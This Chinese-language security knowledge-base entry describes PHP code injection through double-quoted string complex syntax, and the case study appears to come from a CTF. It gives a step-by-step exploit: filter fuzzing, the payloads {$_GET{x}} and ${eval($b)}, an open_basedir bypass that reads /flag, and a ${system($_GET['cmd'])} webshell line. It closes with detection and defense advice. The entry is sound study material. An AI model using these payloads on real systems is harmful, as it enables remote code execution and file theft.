---
id: web-php-rce-double-quoted-complex-syntax-interpolation-eval-injection
title: PHP 双引号字符串复杂语法注入：{$_GET{x}} 插值取参、${eval($b)} 在字符串求值阶段执行表达式（无需闭合引号）
type: scenario
domain: web
path: web/php/rce
technique: php-double-quoted-complex-syntax-interpolation-eval-injection
tags:
- php
- rce
- code-injection
- string-interpolation
- complex-syntax
- variable-variable
- eval
- quote-free
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1284
  verified_at: '2026-12-15T03:39:12+08:00'
  notes: 已对照原文与图 17/18/19/58 核对：fuzz 字符集/长度（position0 max3 取 0-9a-i、position1 max13 取 0-9a-p）、targeting b 写 {$_GET{x}}、targeting c 写 ${eval($b)}、launch 带 x 代码、PHP 双引号复杂语法原理均一致；按同 sink 变体保留；未实机复现。
url: /docs/web/php/rce/web-php-rce-double-quoted-complex-syntax-interpolation-eval-injection/
draft: false
kb_aliases:
- PHP 复杂变量 注入
- '{...} 字符串插值注入'
- ${eval(...)} 代码执行
- 双引号字符串求值 eval
- PHP complex syntax injection
- 字符串插值 代码注入
---

## 一句话结论

当应用把用户可控内容拼进 PHP **双引号字符串**并在之后解析/保存执行（如 `$b = "{$_GET{x}}";`、`$c = "${eval($b)}";`）时，不必闭合引号也能代码执行：复杂语法 `{$...}` 会在字符串解析时把 `$_GET['x']` 的值插值进字符串，而 `${expr}` 的形式会**对 expr 求值**——`${eval($b)}` 直接执行 `$b` 里的 PHP 代码。原文的“targeting”接口把两次写入的值放进 `$<名> = "<值>";` 模板（launch 时打印 `Setting target: $b = "{$_GET{x}}";`），先写 `$b = "{$_GET{x}}"` 再从 x 参数取代码、再写 `$c = "${eval($b)}"`，launch 时即执行 `?x=<php代码>`，无需 `"` `;` 闭合。

## 原理

- **PHP 双引号字符串的复杂语法**：双引号（和 heredoc）里除了 `$var`/`$arr[key]` 简单语法，还支持「复杂（花括号）语法」`{$expr}`——花括号内可以是任意表达式（`{$_GET{x}}`、`{$obj->method()}`）；以及 `${expr}`，其 expr 会在字符串解析阶段被求值，因此 `${eval($b)}`、`${system($_GET[c])}` 这类写法会执行函数。
- **求值发生在字符串解析阶段**：整段 `"... "` 的内容在编译/执行时被求值拼接；引号只是字面量边界，里面的 `${...}` 不是文本而是表达式。
- **为什么闭合引号路线常被堵**：常规代码注入需要 `"` 或 `'` 去闭合字符串模板、再写 `;` 和语句——防护常把这些字符或 `eval/system` 关键字加入黑名单。`{$...}`/`${...}` 只需要 `$ { }` 与标识符（变量/函数名字符），不需要引号和分号，绕开这类过滤。
- **两阶段构造（原文）**：
  1. 令 `$b = "{$_GET{x}}"`：复杂语法把 GET 参数 `x` 的值（攻击者想执行的 PHP 代码）插值成 `$b` 的值；
  2. 令 `$c = "${eval($b)}"`：`${expr}` 对 `eval($b)` 求值 → 执行 `$b` 中的代码；
  3. 触发 launch（打印/求值这些 target 字符串）时执行；`x` 传 `chdir('css');ini_set('open_basedir','..');...;echo(file_get_contents('/flag'));` 之类绕过 open_basedir 的代码即可读文件。
- **受限字符/长度时怎么选 payload**：接口对「targeting 的 code/position 字段」有字符与长度过滤；原文用 fuzzer 发送 `targeting 0 1`、逐字符替换并观察 `bad code`/`bad position`/`too long` 与 `"code":0` 回显，摸清允许字符集与最大长度（如首字段 maxLength 3、可取 `0-9a-i`；第二字段 maxLength 13、可取 `0-9a-p`），再选只含允许字符的 `b`/`c`/`{$_GET{x}}`/`${eval($b)}` 组合。

## 触发条件

- 用户可控输入被写进 PHP 双引号字符串模板（配置/脚本生成模板、或直接 `eval` 的双引号串），且后续会被 PHP 解析执行。
- 过滤只做引号/分号/关键字黑名单，未禁 `${`、`{$`、`$_GET` 等复杂语法与超全局变量。
- 若字段有字符/长度限制，允许字符集里仍含 `$ { } _`（或可通过变量/超全局短名凑出）。

## 利用步骤

1. 摸清过滤：fuzz 两个字段（如 `targeting 0 1` 逐字符替换），记录返回 `bad code`/`bad position`/`too long` 与成功 `"code":0` 时的允许字符和长度。
2. 先写入取参表达式：`targeting b {$_GET{x}}`（或等价，视字段含义/顺序）。
3. 再写入求值表达式：`targeting c ${eval($b)}`。
4. 触发执行（`launch`），同时 `x=<要跑的 PHP 代码>`；代码里可先 `ini_set/chdir` 绕过 open_basedir 再 `file_get_contents` 读目标文件。

## PoC

```text
# 两阶段替换（原文）
targeting b {$_GET{x}}
targeting c ${eval($b)}
launch           # 携带 x=chdir('css');ini_set('open_basedir','..');chdir('..');chdir('..');chdir('..');chdir('..');ini_set('open_basedir','/');echo(file_get_contents('/flag'));

# 等价最小示例（$a 被放在双引号模板里）
$a = "${system($_GET['cmd'])}";
```

原文目标为「targeting」监控系统：`targeting [code] [position]` 写入 `$<名> = "<值>";` 模板，`launch` 时回显/求值。

## 变体与关联

- 同 sink（双引号字符串 `${...}` 插值求值）的真实插件配置注入：[[web-php-rce-imageuploader-pluginconfig-newpath-interpolation-getshell]]（`newpath=${${eval($_POST[123])}}`）。
- 配置模板双引号二次解析类：[[web-php-rce-douphp-config-reinstall-file-put-contents]]、[[web-php-rce-qibo-cms-variable-overwrite-eval-db-webshell]]、[[web-php-rce-seacms-ebak-backup-mypath-traversal-tablename-config-injection]]。
- 拿到代码执行后的 open_basedir 绕过见 [[web-php-open-basedir-bypass-classic-methods]]。
- 同题的 TOTP 前端泄露与 SQL 注入链条见 [[web-generic-auth-client-side-totp-js-secret-replay-pyotp]]、[[web-generic-sqli-space-delimited-command-parser-comment-space-totp]]。

## 检测与防御

- 检测：生成/落盘的 PHP 文本里出现 `${`、`{$`、`$_GET`、`eval(` 等复杂语法/危险函数；WAF 对双引号模板参数出现 `$ { }` 组合告警；fuzz 响应 `bad code/bad position/too long` 侧信道本身即被利用。
- 防御：绝不把用户输入拼进双引号 PHP 字符串（用单引号常量/占位符或 `var_export`/`sprintf('%s', ...)` 后再赋值的变量）；对生成代码做语法级审计而非字符黑名单；禁用 `eval`/危险函数；输出上下文正确编码。
